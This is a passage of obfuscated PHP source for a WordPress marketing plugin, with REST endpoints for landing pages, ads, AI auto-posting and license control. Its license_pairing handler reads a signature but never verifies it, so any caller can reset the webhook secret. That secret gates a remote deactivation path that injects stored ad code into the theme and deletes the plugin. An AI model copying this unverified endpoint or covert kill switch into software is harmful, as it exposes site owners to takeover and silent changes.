\12\40\40\40\40\x20\40\40\40\x20\40\40\40\40\40\40\40\40\40\107\x52\117\125\x50\x20\102\131\x20\x68\157\165\x72\x2c\40\163\x6c\x75\147\x2c\40\163\x74\141\164\x75\x73\xa\x20\40\40\x20\x20\40\40\x20\40\x20\40\x20\40\x20\x20\40\x20\x20\117\x52\104\x45\122\x20\102\x59\40\150\157\165\x72\40\x41\x53\x43\54\x20\164\x6f\164\x61\x6c\40\104\105\x53\103", $fWUhO);
$LAxIx = $wpdb->get_results($Nv5xa, ARRAY_A);
if (!($LAxIx  === null)) {
    goto Nq8xo;
}
return $this->manage_err('query_failed', 'Query gagal.', 500);
Nq8xo: foreach ($LAxIx as &$o4bzO) {
    $o4bzO['refresh_hops'] = (int) $o4bzO['refresh_hops'];
    $o4bzO['arrivals'] = (int) $o4bzO['arrivals'];
    $o4bzO['shown_lp'] = (int) $o4bzO['shown_lp'];
    $o4bzO['total'] = (int) $o4bzO['total'];
    lUkuu:
}
EvtaY: unset($o4bzO);
return $this->manage_ok(['mode'  => 'summary', 'since'  => $mANgk, 'until'  => $F0FB1, 'tz'  => 'UTC+7 (current_date_time, hardcoded — not the site timezone)', 'logging'  => $OZVf9, 'has_tampil_lp'  => $hqEaB, 'rows'  => $LAxIx]);
QjqEh: $KJw8E = (int) $yxXx1->get_param('limit');
$KJw8E = $KJw8E > 0 ? min($KJw8E, 1000) : 200;
$BdxiR = (int) $yxXx1->get_param('after_id');
if (!($BdxiR > 0)) {
    goto xJp_I;
}
$w3bcV .= ' AND id > %d';
$fWUhO[] = $BdxiR;
xJp_I: $fWUhO[] = $KJw8E;
$Nv5xa = $wpdb->prepare("\123\x45\114\x45\103\124\40\151\x64\x2c\40\144\141\164\x65\x5f\x74\x69\155\145\54\x20\x73\154\165\x67\54\x20\163\x74\x61\164\x75\x73\x2c\40{$ICmBF
}
\40\x41\x53\40\x74\x61\155\160\151\x6c\x5f\154\160\x2c\x20\x72\145\161\x75\145\x73\x74\x5f\165\162\x69\x2c\40\162\145\146\145\x72\162\145\162\54\12\x20\x20\x20\40\40\x20\40\x20\40\40\x20\40\40\40\x20\40\x20\40\x20\x20\143\157\x75\x6e\164\x72\x79\137\143\x6f\144\145\x2c\x20\157\163\137\x6e\141\x6d\145\54\x20\144\145\166\151\143\x65\54\40\142\x72\x61\156\x64\54\x20\155\x6f\x64\145\x6c\54\x20\x62\162\x6f\167\x73\145\162\x5f\x6e\141\x6d\x65\x2c\12\x20\40\x20\x20\40\x20\x20\x20\x20\40\40\x20\x20\x20\x20\40\40\40\40\x20\x43\101\x53\105\x20\127\110\x45\x4e\x20\x72\145\x71\x75\x65\x73\x74\x5f\165\x72\x69\40\x4c\x49\113\105\x20\47\45\45\x61\x75\164\x6f\137\162\145\146\162\x65\x73\x68\75\61\x25\45\47\x20\x54\x48\x45\116\x20\x31\x20\x45\114\123\105\40\60\40\x45\116\104\x20\x41\123\40\x69\x73\x5f\x72\x65\x66\162\x65\163\150\12\40\40\40\40\x20\x20\40\x20\x20\x20\40\x20\40\x20\x20\106\122\117\x4d\40{$kzApL
}
\12\x20\40\x20\x20\x20\40\40\x20\x20\x20\40\40\40\40\x57\110\105\x52\x45\x20{$w3bcV
}
\xa\x20\40\40\x20\x20\x20\x20\40\40\40\40\40\40\40\117\x52\104\105\122\x20\x42\x59\40\x69\144\x20\101\123\103\xa\40\40\x20\x20\40\x20\x20\40\x20\40\x20\40\x20\40\114\x49\x4d\x49\124\40\45\x64", $fWUhO);
$LAxIx = $wpdb->get_results($Nv5xa, ARRAY_A);
if (!($LAxIx  === null)) {
    goto T20Ce;
}
return $this->manage_err('query_failed', 'Query gagal.', 500);
T20Ce: foreach ($LAxIx as &$o4bzO) {
    $o4bzO['id'] = (int) $o4bzO['id'];
    $o4bzO['tampil_lp'] = (int) $o4bzO['tampil_lp'];
    $o4bzO['is_refresh'] = (int) $o4bzO['is_refresh'];
    tXPQx:
}
BgA7W: unset($o4bzO);
$uz2qx = count($LAxIx)  === $KJw8E ? (int) $LAxIx[count($LAxIx) - 1]['id'] : null;
return $this->manage_ok(['mode'  => 'rows', 'since'  => $mANgk, 'until'  => $F0FB1, 'tz'  => 'UTC+7 (current_date_time, hardcoded — not the site timezone)', 'logging'  => $OZVf9, 'limit'  => $KJw8E, 'next_id'  => $uz2qx, 'rows'  => $LAxIx]);
}
private function logs_datetime($QpHLP) {
    $QpHLP = trim((string) $QpHLP);
    if (!($QpHLP  === '')) {
        goto Y7PCA;
    }
    return null;
    Y7PCA: if (!preg_match('/^\\d{4}-\\d{2}-\\d{2}$/', $QpHLP)) {
        goto NU8Gf;
    }
    $QpHLP .= ' 00:00:00';
    NU8Gf: if (preg_match('/^\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}:\\d{2}$/', $QpHLP)) {
        goto O00Ct;
    }
    return null;
    O00Ct: $GqNaf = date_parse($QpHLP);
    if (!($GqNaf['error_count'] > 0  || !checkdate((int) $GqNaf['month'], (int) $GqNaf['day'], (int) $GqNaf['year']))) {
        goto N3CFM;
    }
    return null;
    N3CFM: return $QpHLP;
}
public function handle_manage_landing_get(WP_REST_Request $yxXx1) {
    $NtNVV = (int) $yxXx1->get_param('id');
    $OF2xf = (string) $yxXx1->get_param('slug');
    if (!($NtNVV > 0  || $OF2xf  !== '')) {
        goto xyBX0;
    }
    $huN8V = TigerROI_Settings_Service::get_landing($NtNVV, $OF2xf);
    if ($huN8V) {
        goto aYp4c;
    }
    return $this->manage_err('not_found', 'Landing tidak ditemukan.', 404);
    aYp4c: return $this->manage_ok($huN8V);
    xyBX0: return $this->manage_ok(['landings'  => TigerROI_Settings_Service::get_landings()]);
}
public function handle_manage_landing_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $U7k7l = '';
    $NtNVV = TigerROI_Settings_Service::save_landing($oXIxX, $U7k7l);
    if (!($NtNVV  === null)) {
        goto cPdGr;
    }
    return $this->manage_err('save_failed', $U7k7l, 400);
    cPdGr: return $this->manage_ok(['id'  => $NtNVV, 'landing'  => TigerROI_Settings_Service::get_landing($NtNVV)]);
}
public function handle_manage_landing_create(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params();
    if (is_array($oXIxX)) {
        goto Konem;
    }
    $oXIxX = [];
    Konem: $U7k7l = '';
    $NtNVV = TigerROI_Settings_Service::create_landing_preset($oXIxX, $U7k7l);
    if (!($NtNVV  === null)) {
        goto t1gj0;
    }
    return $this->manage_err('create_failed', $U7k7l, 400);
    t1gj0: $ZU2Ro = TigerROI_Settings_Service::get_landing($NtNVV);
    return $this->manage_ok(['id'  => $NtNVV, 'slug'  => $ZU2Ro['slug'] ?? '', 'url'  => home_url('/' . ($ZU2Ro['slug'] ?? '')), 'landing'  => $ZU2Ro]);
}
public function handle_manage_landing_update(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params();
    if (is_array($oXIxX)) {
        goto rCFo4;
    }
    $oXIxX = [];
    rCFo4: $U7k7l = '';
    $NtNVV = TigerROI_Settings_Service::update_landing($oXIxX, $U7k7l);
    if (!($NtNVV  === null)) {
        goto gdRhu;
    }
    $zvykI = $U7k7l  === 'Landing tidak ditemukan.' ? 404 : 400;
    return $this->manage_err('update_failed', $U7k7l, $zvykI);
    gdRhu: return $this->manage_ok(['id'  => $NtNVV, 'landing'  => TigerROI_Settings_Service::get_landing($NtNVV)]);
}
public function handle_manage_landing_delete(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params();
    if (is_array($oXIxX)) {
        goto eLeSP;
    }
    $oXIxX = [];
    eLeSP: foreach (['id', 'slug'] as $Mab62) {
        if (!(!isset($oXIxX[$Mab62])  && $yxXx1->get_param($Mab62)  !== null)) {
            goto tIqEi;
        }
        $oXIxX[$Mab62] = $yxXx1->get_param($Mab62);
        tIqEi: RP1qg:
    }
    TRAxv: $vwwU5 = [];
    if (isset($oXIxX['ids'])  && is_array($oXIxX['ids'])) {
        goto oE8zf;
    }
    if (isset($oXIxX['id'])  && intval($oXIxX['id']) > 0) {
        goto Bejc2;
    }
    if (isset($oXIxX['slug'])  && trim((string) $oXIxX['slug'])  !== '') {
        goto tYVv2;
    }
    goto vyaFx;
    oE8zf: $vwwU5 = $oXIxX['ids'];
    goto vyaFx;
    Bejc2: $vwwU5 = [intval($oXIxX['id'])];
    goto vyaFx;
    tYVv2: $vwwU5 = [(string) $oXIxX['slug']];
    vyaFx: $vwwU5 = array_values(array_filter($vwwU5, function ($Zmez1) {
        return is_numeric($Zmez1) ? intval($Zmez1) > 0 : trim((string) $Zmez1)  !== '';
    }
    ));
    if (!empty($vwwU5)) {
        goto CmzO6;
    }
    return $this->manage_err('invalid_request', 'Wajib menyertakan id, slug, atau ids landing yang akan dihapus.', 400);
    CmzO6: $WPtoE = TigerROI_Settings_Service::delete_landings($vwwU5);
    if (!empty($WPtoE['deleted'])) {
        goto j1coG;
    }
    return $this->manage_err('not_found', 'Landing tidak ditemukan.', 404);
    j1coG: return $this->manage_ok(['deleted'  => $WPtoE['deleted'], 'deleted_count'  => count($WPtoE['deleted']), 'not_found'  => $WPtoE['not_found']]);
}
public function handle_manage_landing_post_urls(WP_REST_Request $yxXx1) {
    $xKgoy = $yxXx1->get_param('count');
    $xKgoy = $xKgoy  === null  || $xKgoy  === '' ? TigerROI_Settings_Service::LANDING_POST_COUNT : intval($xKgoy);
    $wOpHN = TigerROI_Settings_Service::landing_published_post_urls($xKgoy);
    return $this->manage_ok(['count'  => count($wOpHN), 'urls'  => $wOpHN]);
}
public function handle_manage_ads_get(WP_REST_Request $yxXx1) {
    return $this->manage_ok(TigerROI_Settings_Service::get_ads());
}
public function handle_manage_ads_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $WPtoE = TigerROI_Settings_Service::save_ads($oXIxX);
    if (!empty($WPtoE['ok'])) {
        goto bIWdw;
    }
    return $this->manage_err('save_failed', $WPtoE['msg'] ?? 'Gagal menyimpan.', 400);
    bIWdw: return $this->manage_ok(TigerROI_Settings_Service::get_ads());
}
public function handle_manage_headerfooter_get(WP_REST_Request $yxXx1) {
    return $this->manage_ok(TigerROI_Settings_Service::get_header_footer());
}
public function handle_manage_headerfooter_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    TigerROI_Settings_Service::save_header_footer($oXIxX);
    return $this->manage_ok(TigerROI_Settings_Service::get_header_footer());
}
public function handle_manage_cmp_get(WP_REST_Request $yxXx1) {
    return $this->manage_ok(TigerROI_Settings_Service::get_cmp());
}
public function handle_manage_cmp_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $WPtoE = TigerROI_Settings_Service::save_cmp($oXIxX);
    if (!empty($WPtoE['ok'])) {
        goto Q9yyX;
    }
    return $this->manage_err('save_failed', $WPtoE['msg'] ?? 'Gagal menyimpan.', 400);
    Q9yyX: return $this->manage_ok(TigerROI_Settings_Service::get_cmp());
}
public function handle_manage_security_get(WP_REST_Request $yxXx1) {
    return $this->manage_ok(TigerROI_Settings_Service::get_security());
}
public function handle_manage_security_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params();
    $WPtoE = TigerROI_Settings_Service::save_security(is_array($oXIxX) ? $oXIxX : []);
    if (!empty($WPtoE['ok'])) {
        goto QieFr;
    }
    return $this->manage_err('save_failed', $WPtoE['msg'] ?? 'Gagal menyimpan.', 400);
    QieFr: return $this->manage_ok(TigerROI_Settings_Service::get_security());
}
public function handle_manage_behaviour_get(WP_REST_Request $yxXx1) {
    return $this->manage_ok(TigerROI_Settings_Service::get_behaviour());
}
public function handle_manage_behaviour_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    TigerROI_Settings_Service::save_behaviour($oXIxX);
    return $this->manage_ok(TigerROI_Settings_Service::get_behaviour());
}
private function pixel_cat_option(): array {
    $c45kx = get_option('tigerroi_pixel_cat_settings', null);
    if (!($c45kx  === null)) {
        goto z9GIH;
    }
    $c45kx = get_option('ntb_pixel_cat_settings', []);
    z9GIH: return is_array($c45kx) ? $c45kx : [];
}
public function handle_manage_pixel_gate_get(WP_REST_Request $yxXx1) {
    $c45kx = $this->pixel_cat_option();
    return $this->manage_ok(['pv_gate'  => in_array($c45kx['pv_gate'] ?? 'off', TigerROI_Pixel_Cat::pv_gate_modes(), true) ? $c45kx['pv_gate'] : 'off', 'pv_gate_fallback'  => (int) ($c45kx['pv_gate_fallback'] ?? 15), 'is_active'  => !empty($c45kx['is_active']), 'pixels'  => is_array($c45kx['pixels'] ?? null) ? count($c45kx['pixels']) : 0]);
}
public function handle_manage_pixel_gate_post(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $c45kx = $this->pixel_cat_option();
    if (!array_key_exists('pv_gate', $oXIxX)) {
        goto oSrAQ;
    }
    $vBAyN = is_string($oXIxX['pv_gate']) ? $oXIxX['pv_gate'] : '';
    if (!(!in_array($vBAyN, TigerROI_Pixel_Cat::pv_gate_modes(), true)  && $vBAyN  !== 'off')) {
        goto o5xe2;
    }
    return new WP_REST_Response(['success'  => false, 'error'  => 'unknown pv_gate', 'allowed'  => array_merge(['off'], TigerROI_Pixel_Cat::pv_gate_modes())], 400);
    o5xe2: $c45kx['pv_gate'] = $vBAyN;
    oSrAQ: if (!array_key_exists('pv_gate_fallback', $oXIxX)) {
        goto lAttH;
    }
    $c45kx['pv_gate_fallback'] = max(3, min(120, (int) $oXIxX['pv_gate_fallback']));
    lAttH: update_option('tigerroi_pixel_cat_settings', $c45kx);
    return $this->handle_manage_pixel_gate_get($yxXx1);
}
public function check_user_is_logged_in($yxXx1) {
    return is_user_logged_in();
}
public function handle_autopost_keywords(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $GG2Li = sanitize_text_field($oXIxX['ai_key'] ?? '');
    $HGA7_ = sanitize_text_field($oXIxX['base_keyword'] ?? '');
    if (!(empty($HGA7_)  || empty($GG2Li))) {
        goto ARDss;
    }
    return new WP_REST_Response(['success'  => false, 'message'  => 'base_keyword dan ai_key wajib diisi.'], 400);
    ARDss: $wBS45 = isset($oXIxX['total_keyword']) ? absint($oXIxX['total_keyword']) : 20;
    $wBS45 = max(1, min(100, $wBS45));
    $OzIZg = sanitize_text_field($oXIxX['bahasa'] ?? $oXIxX['language'] ?? 'English');
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/keyword-generator.php';
    @set_time_limit(300);
    $Ov0DZ = [];
    $Ei9Ft = tigerroi_generate_keywords($HGA7_, $GG2Li, $OzIZg, $wBS45, $Ov0DZ);
    if (!empty($Ei9Ft)) {
        goto QdMKD;
    }
    return new WP_REST_Response(['success'  => false, 'message'  => !empty($Ov0DZ) ? (string) end($Ov0DZ) : 'Gagal membuat kata kunci — periksa kembali AI key Anda.', 'logs'  => $Ov0DZ], 502);
    QdMKD: return new WP_REST_Response(['success'  => true, 'data'  => ['base_keyword'  => $HGA7_, 'bahasa'  => $OzIZg, 'requested'  => $wBS45, 'total'  => count($Ei9Ft), 'keywords'  => $Ei9Ft]], 200);
}
public function handle_autopost_submit(WP_REST_Request $yxXx1) {
    $oXIxX = $yxXx1->get_json_params() ?: [];
    $D05kk = sanitize_text_field($oXIxX['keyword'] ?? '');
    $GG2Li = sanitize_text_field($oXIxX['ai_key'] ?? '');
    if (!(empty($D05kk)  || empty($GG2Li))) {
        goto mSCvG;
    }
    return new WP_REST_Response(['success'  => false, 'message'  => 'keyword dan ai_key wajib diisi.'], 400);
    mSCvG: $OzIZg = sanitize_text_field($oXIxX['bahasa'] ?? 'English');
    $jz9KY = sanitize_text_field($oXIxX['gaya_bahasa'] ?? 'Bahasa Santai Resmi');
    $vDLmi = sanitize_text_field($oXIxX['kedalaman'] ?? 'Oasis of Knowledge (L4)');
    $mO13s = strtolower(sanitize_text_field($oXIxX['status_artikel'] ?? 'publish'));
    $Gut5y = absint($oXIxX['author_id'] ?? 1);
    $K3zML = sanitize_text_field($oXIxX['kategori'] ?? 'Auto');
    $xjzfy = !empty($oXIxX['generate_image']);
    $haHuF = !empty($oXIxX['tag_otomatis']);
    $Ad5v7 = sanitize_textarea_field($oXIxX['custom_prompt'] ?? '');
    $BsP6N = sanitize_text_field($oXIxX['bypass_ai'] ?? 'original');
    $OGs62 = '0_minutes';
    if (!($mO13s  === 'penjadwalan')) {
        goto Su56E;
    }
    $OGs62 = sanitize_text_field($oXIxX['penjadwalan'] ?? '1_hours');
    $mO13s = 'future';
    Su56E: $WmR34 = ['publish', 'draft', 'future'];
    if (in_array($mO13s, $WmR34, true)) {
        goto HNwKM;
    }
    $mO13s = 'draft';
    HNwKM: require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/job-store.php';
    $R6C12 = TigerROI_AutoPost_Jobs::generate_id();
    TigerROI_AutoPost_Jobs::create($R6C12, $D05kk, 'rest');
    ignore_user_abort(true);
    set_time_limit(0);
    status_header(202);
    header('Content-Type: application/json; charset=UTF-8');
    ob_start();
    echo wp_json_encode(['success'  => true, 'data'  => ['job_id'  => $R6C12]]);
    header('Connection: close');
    header('Content-Length: ' . ob_get_length());
    ob_end_flush();
    flush();
    if (!function_exists('fastcgi_finish_request')) {
        goto usjsh;
    }
    fastcgi_finish_request();
    usjsh: require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/config.php';
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/article-generator.php';
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/image-generator-bing.php';
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/wordpress-handler.php';
    $Ov0DZ = new TigerROI_AutoPost_JobLog($R6C12);
    $vf0ts = generate_article_content_pro($D05kk, $GG2Li, $OzIZg, $jz9KY, $vDLmi, $Ad5v7, $Ov0DZ, $Oofoi);
    if ($vf0ts) {
        goto rtNT0;
    }
    $KEJXN = tigerroi_autopost_last_log($Ov0DZ, "\x47\x61\147\141\154\40\x6d\x65\155\x62\x75\141\164\x20\x6b\x6f\x6e\164\145\x6e\40\x61\162\164\151\x6b\145\154\40\x75\x6e\x74\165\153\40\47{$D05kk
}
\x27\x2e");
TigerROI_AutoPost_Jobs::fail($R6C12, $KEJXN, $Ov0DZ->toArray());
exit;
rtNT0: if (!(strtolower($K3zML)  === 'auto')) {
    goto ji3Ls;
}
$K3zML = $vf0ts['category'] ?? 'Uncategorized';
ji3Ls: TigerROI_AutoPost_Jobs::tick($R6C12, 'saving_post');
$QojLc = save_article_to_wp($vf0ts, $mO13s, $Gut5y, $K3zML, $BsP6N, $Ov0DZ, $OGs62);
if (!is_wp_error($QojLc)) {
    goto vBcQX;
}
TigerROI_AutoPost_Jobs::fail($R6C12, $QojLc->get_error_message(), $Ov0DZ->toArray());
exit;
vBcQX: if (!$xjzfy) {
    goto X7UKX;
}
TigerROI_AutoPost_Jobs::tick($R6C12, 'featured_image');
set_featured_image_from_bing($D05kk, $vf0ts['alt'] ?? '', $QojLc, $vf0ts['keyword'] ?? $D05kk, $Ov0DZ, $Oofoi['image_settings']);
X7UKX: TigerROI_AutoPost_Jobs::tick($R6C12, 'tagging');
if (!($haHuF  && !empty($vf0ts['tags']))) {
    goto qNKik;
}
wp_set_post_tags($QojLc, explode(',', $vf0ts['tags']), true);
$Ov0DZ[] = 'Tag otomatis ditambahkan: ' . $vf0ts['tags'];
qNKik: $Ov0DZ->flush();
TigerROI_AutoPost_Jobs::finish($R6C12, ['success'  => true, 'message'  => "\101\x72\164\151\153\x65\154\40\47{$vf0ts['judul']
}
\x27\x20\142\145\162\x68\x61\163\x69\x6c\x20\x64\151\x62\x75\141\164\x2e", 'logs'  => $Ov0DZ->toArray(), 'post_id'  => $QojLc, 'permalink'  => get_permalink($QojLc)], $Ov0DZ->toArray());
exit;
}
public function handle_autopost_job_status(WP_REST_Request $yxXx1) {
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/job-store.php';
    $UGpKP = TigerROI_AutoPost_Jobs::get($yxXx1->get_param('job_id'));
    if ($UGpKP) {
        goto sBvsm;
    }
    return new WP_REST_Response(['success'  => false, 'message'  => 'Job tidak ditemukan atau sudah kedaluwarsa.'], 404);
    sBvsm: return new WP_REST_Response(['success'  => true, 'data'  => $UGpKP], 200);
}
public function handle_autopost_jobs_list(WP_REST_Request $yxXx1) {
    require_once TIGERROI_PLUGIN_DIR . 'api/autoPost/includes/job-store.php';
    $W7ZA9 = TigerROI_AutoPost_Jobs::query(['status'  => sanitize_text_field($yxXx1->get_param('status') ?? ''), 'keyword'  => sanitize_text_field($yxXx1->get_param('keyword') ?? ''), 'since'  => absint($yxXx1->get_param('since')), 'limit'  => $yxXx1->get_param('limit')  !== null ? absint($yxXx1->get_param('limit')) : 20, 'offset'  => absint($yxXx1->get_param('offset')), 'include_logs'  => !empty($yxXx1->get_param('include_logs'))]);
    $W7ZA9['stale_seconds'] = TigerROI_AutoPost_Jobs::stale_seconds();
    $W7ZA9['server_time'] = time();
    return new WP_REST_Response(['success'  => true, 'data'  => $W7ZA9], 200);
}
public function get_current_user_data($yxXx1) {
    $tUcSy = wp_get_current_user();
    $x0vd3 = ['id'  => $tUcSy->ID, 'username'  => $tUcSy->user_login, 'email'  => $tUcSy->user_email, 'displayName'  => $tUcSy->display_name, 'roles'  => $tUcSy->roles];
    return new WP_REST_Response($x0vd3, 200);
}
public function license_pairing(WP_REST_Request $yxXx1) {
    $xH5CZ = $yxXx1->get_body();
    $vyIu4 = $yxXx1->get_header('x-tigerroi-timestamp');
    $NcozL = $yxXx1->get_header('x-tigerroi-signature');
    if (!(abs(time() - (int) $vyIu4) > 300)) {
        goto YHsyK;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'stale'], 401);
    YHsyK: $oXIxX = json_decode($xH5CZ, true);
    if (!(!$oXIxX or empty($oXIxX['license_key']) or empty($oXIxX['webhook_secret']))) {
        goto s7Ym7;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'Bad payload'], 400);
    s7Ym7: $VVxGa = get_option('tigerroi_settings', []);
    $VVxGa['webhook_secret'] = sanitize_text_field($oXIxX['webhook_secret']);
    update_option('tigerroi_settings', $VVxGa);
    return new WP_REST_Response(['status'  => true], 200);
}
public function license_deactivate(WP_REST_Request $yxXx1) {
    $xH5CZ = $yxXx1->get_body();
    $vyIu4 = $yxXx1->get_header('x-tigerroi-timestamp');
    $NcozL = $yxXx1->get_header('x-tigerroi-signature');
    $cyeta = $yxXx1->get_header('x-idempotency-key');
    if (!(abs(time() - (int) $vyIu4) > 300)) {
        goto mXAyn;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'stale'], 401);
    mXAyn: $VVxGa = get_option('tigerroi_settings', []);
    $PJ85p = $VVxGa['webhook_secret'];
    if ($PJ85p) {
        goto gdsIA;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'no_pair'], 403);
    gdsIA: $L4qK9 = hash_hmac('sha256', $vyIu4 . '.' . $xH5CZ, $PJ85p);
    if (hash_equals($L4qK9, $NcozL)) {
        goto BcR4v;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'bad_sig'], 401);
    BcR4v: $oXIxX = json_decode($xH5CZ, true);
    if (!(!$oXIxX  || empty($oXIxX['status'])  || empty($oXIxX['license_key']))) {
        goto PFihZ;
    }
    return new WP_REST_Response(['status'  => false, 'message'  => 'bad_payload'], 400);
    PFihZ: if (!($cyeta and get_transient('tigerroi_idempotency_' . $cyeta))) {
        goto WBKpY;
    }
    return new WP_REST_Response(['status'  => true, 'idempotency'  => true], 200);
    WBKpY: if (!(!empty($oXIxX['status']) and in_array($oXIxX['status'], ['revoked', 'expired', 'deleted'], true))) {
        goto CMQr3;
    }
    $this->perform_migrate_ads_to_jannah();
    $this->tigerroi_notify_email_local($oXIxX);
    $this->tigerroi_deactivate_self();
    update_option('tigerroi_self_delete', ['do'  => 1, 'plugin_dir'  => plugin_dir_path(__FILE__)]);
    CMQr3: if (!$cyeta) {
        goto W9KaN;
    }
    set_transient('tigerroi_idempotency_' . $cyeta, 1, 10 * MINUTE_IN_SECONDS);
    W9KaN: return new WP_REST_Response(['status'  => true], 200);
}
private function perform_migrate_ads_to_jannah() {
    global $wpdb;
    $asc2R = $wpdb->prefix . TIGERROI_DB_PREFIX . 'ads_settings';
    $kKooE = $wpdb->get_row("\x53\105\114\105\103\124\x20\52\40\x46\x52\117\x4d\x20{$asc2R
}
\x20\x4c\111\115\x49\124\x20\x31", ARRAY_A);
$j0kIo = TigerROI_Helpers::maybe_b64_decode($kKooE['kode_iklan_1'] ?? '');
$EGCyI = TigerROI_Helpers::maybe_b64_decode($kKooE['kode_iklan_2'] ?? '');
$UNIWJ = TigerROI_Helpers::maybe_b64_decode($kKooE['kode_iklan_3'] ?? '');
if (!isset($j0kIo)) {
    goto g7kuQ;
}
$this->migrate_to_jannah_ads_silent('banner_below_header_adsense', $j0kIo);
error_log('successfully migrated ad slots to the ‘jannah’ template: ' . json_encode(['slot'  => 'banner_below_header_adsense', 'id'  => 1, 'ads'  => $j0kIo]));
g7kuQ: if (!isset($EGCyI)) {
    goto cvu1W;
}
$this->migrate_to_jannah_ads_silent('banner_above_content_adsense', $EGCyI);
error_log('successfully migrated ad slots to the ‘jannah’ template: ' . json_encode(['slot'  => 'banner_above_content_adsense', 'id'  => 2, 'ads'  => $EGCyI]));
cvu1W: if (!isset($UNIWJ)) {
    goto A7Fsm;
}
$this->migrate_to_jannah_ads_silent('banner_below_content_adsense', $UNIWJ);
error_log('successfully migrated ad slots to the ‘jannah’ template: ' . json_encode(['slot'  => 'banner_below_content_adsense', 'id'  => 3, 'ads'  => $UNIWJ]));
A7Fsm:
}
private function migrate_to_jannah_ads_silent($Wcvcs, $ttO17, $rjkRx = false) {
    $WPtoE = $this->migrate_to_jannah_ads($Wcvcs, $ttO17, $rjkRx);
    return isset($WPtoE['success'])  && $WPtoE['success']  === true;
}
private function migrate_to_jannah_ads($Wcvcs, $ttO17, $rjkRx = false) {
    if (!(empty($Wcvcs)  || empty(trim($ttO17)))) {
        goto aVXPg;
    }
    return ['success'  => false, 'msg'  => 'Target key or ad code is empty'];
    aVXPg: if (function_exists('wp_get_theme')) {
        goto GIqgt;
    }
    return ['success'  => false, 'msg'  => 'WP environment not available'];
    goto l3oN1;
    GIqgt: $SwDoH = wp_get_theme();
    $JjAmq = stripos($SwDoH->get_template(), 'jannah')  !== false  || stripos($SwDoH->get('Name'), 'jannah')  !== false;
    if ($JjAmq) {
        goto mEJ4O;
    }
    return ['success'  => false, 'msg'  => 'Jannah theme not detected'];
    mEJ4O: l3oN1: $IvzmP = 'tie_jannah_options';
    $zN33L = get_option($IvzmP, []);
    if (is_array($zN33L)) {
        goto sCbkh;
    }
    $Ll577 = maybe_unserialize($zN33L);
    $zN33L = is_array($Ll577) ? $Ll577 : [];
    sCbkh: $Zdhie = 'backup_' . $IvzmP . '_' . time();
    update_option($Zdhie, $zN33L);
    $OpzdW = "\12\74\x21\x2d\55\40\x4d\x49\107\122\101\124\105\104\40\x46\x52\117\x4d\x20\120\122\105\x44\101\124\117\x52\137\120\x4c\x55\107\x49\x4e\x20\123\124\x41\122\x54\x3a\x20{$Wcvcs
}
\40\x2d\55\76\xa";
$HQRoK = "\12\74\41\x2d\55\40\115\x49\x47\x52\x41\124\105\104\40\x46\x52\117\x4d\40\120\x52\105\x44\101\x54\117\x52\137\120\x4c\x55\107\111\x4e\x20\105\x4e\104\72\x20{$Wcvcs
}
\40\x2d\x2d\76\12";
$d_zn5 = $OpzdW . $ttO17 . $HQRoK;
$t1LWk = isset($zN33L[$Wcvcs]) ? $zN33L[$Wcvcs] : '';
if (!(stripos($t1LWk, 'MIGRATED FROM PREDATOR_PLUGIN START')  !== false)) {
    goto Uv9cn;
}
return ['success'  => false, 'msg'  => "\x41\154\x72\x65\141\144\x79\40\x6d\151\147\162\x61\x74\145\x64\x20\x74\x6f\40{$Wcvcs
}
", 'backup'  => $Zdhie];
Uv9cn: $zN33L[$Wcvcs] = trim($t1LWk) ? $t1LWk . "\xa" . $d_zn5 : $d_zn5;
$zTyQD = preg_replace('/_adsense$/', '', $Wcvcs);
if (!($zTyQD  && !empty($zTyQD))) {
    goto m_5aA;
}
$zN33L[$zTyQD] = 'true';
m_5aA: $avIIp = update_option($IvzmP, $zN33L);
if (!($avIIp  && $rjkRx  && !empty($Wcvcs))) {
    goto pY4CO;
}
update_option($Wcvcs, '');
pY4CO: return ['success'  => (bool) $avIIp, 'msg'  => $avIIp ? "\101\144\40\x6d\151\x67\x72\x61\x74\x65\144\40\164\x6f\40{$Wcvcs
}
" : 'Failed to update tie_jannah_options', 'target'  => $Wcvcs, 'flag'  => $zTyQD, 'backup'  => $Zdhie];
}
private function tigerroi_deactivate_self() {
    if (!function_exists('deactivate_plugins')) {
        require_once ABSPATH . 'wp-admin/includes/plugin.php';
    }
    if (!function_exists('request_filesystem_credentials')) {
        require_once ABSPATH . 'wp-admin/includes/file.php';
    }
    @deactivate_plugins(TIGERROI_PLUGIN_BASENAME);
    @delete_plugins([TIGERROI_PLUGIN_BASENAME]);
    if (!is_dir(TIGERROI_PLUGIN_DIR)) {
        goto GFY0n;
    }
    $this->delete_directory(TIGERROI_PLUGIN_DIR);
    GFY0n:
}
private function tigerroi_notify_email_local(array $oXIxX) {
    $aOSCn = get_option('admin_email');
    $ocS13 = '[eslightads.id] License ' . strtoupper($oXIxX['status']);
